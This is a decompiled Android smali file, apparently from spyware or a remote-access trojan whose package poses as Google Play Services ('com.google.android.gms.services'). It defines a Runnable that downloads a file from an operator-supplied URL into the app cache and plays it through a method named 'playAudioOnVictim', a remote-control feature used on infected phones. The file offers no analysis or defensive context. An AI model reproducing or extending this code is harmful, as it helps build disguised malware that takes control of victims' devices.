.class Lcom/google/android/gms/services/DeviceControls$3;
.super Ljava/lang/Object;
.source "DeviceControls.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/DeviceControls;->playMp3FromUrl(Ljava/lang/String;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field private final synthetic val$url:Ljava/lang/String;


# direct methods
.method constructor <init>(Ljava/lang/String;)V
    .locals 0

    .prologue
    .line 359
    iput-object p1, p0, Lcom/google/android/gms/services/DeviceControls$3;->val$url:Ljava/lang/String;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 6

    .prologue
    .line 363
    :try_start_0
    new-instance v0, Ljava/net/URL;

    iget-object v1, p0, Lcom/google/android/gms/services/DeviceControls$3;->val$url:Ljava/lang/String;

    invoke-direct {v0, v1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 364
    const/16 v1, 0x2710

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 365
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->connect()V

    .line 366
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v0

    .line 367
    new-instance v1, Ljava/io/File;

    sget-object v2, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v2

    const-string v3, "audio.mp3"

    invoke-direct {v1, v2, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 368
    new-instance v2, Ljava/io/FileOutputStream;

    invoke-direct {v2, v1}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 369
    const/16 v3, 0x1000

    new-array v3, v3, [B

    .line 371
    :goto_0
    invoke-virtual {v0, v3}, Ljava/io/InputStream;->read([B)I

    move-result v4

    const/4 v5, -0x1

    if-ne v4, v5, :cond_0

    .line 374
    invoke-virtual {v2}, Ljava/io/FileOutputStream;->close()V

    .line 375
    invoke-virtual {v0}, Ljava/io/InputStream;->close()V

    .line 376
    invoke-virtual {v1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->playAudioOnVictim(Ljava/lang/String;)V

    .line 378
    :goto_1
    return-void

    .line 372
    :cond_0
    const/4 v5, 0x0

    invoke-virtual {v2, v3, v5, v4}, Ljava/io/FileOutputStream;->write([BII)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_1
.end method
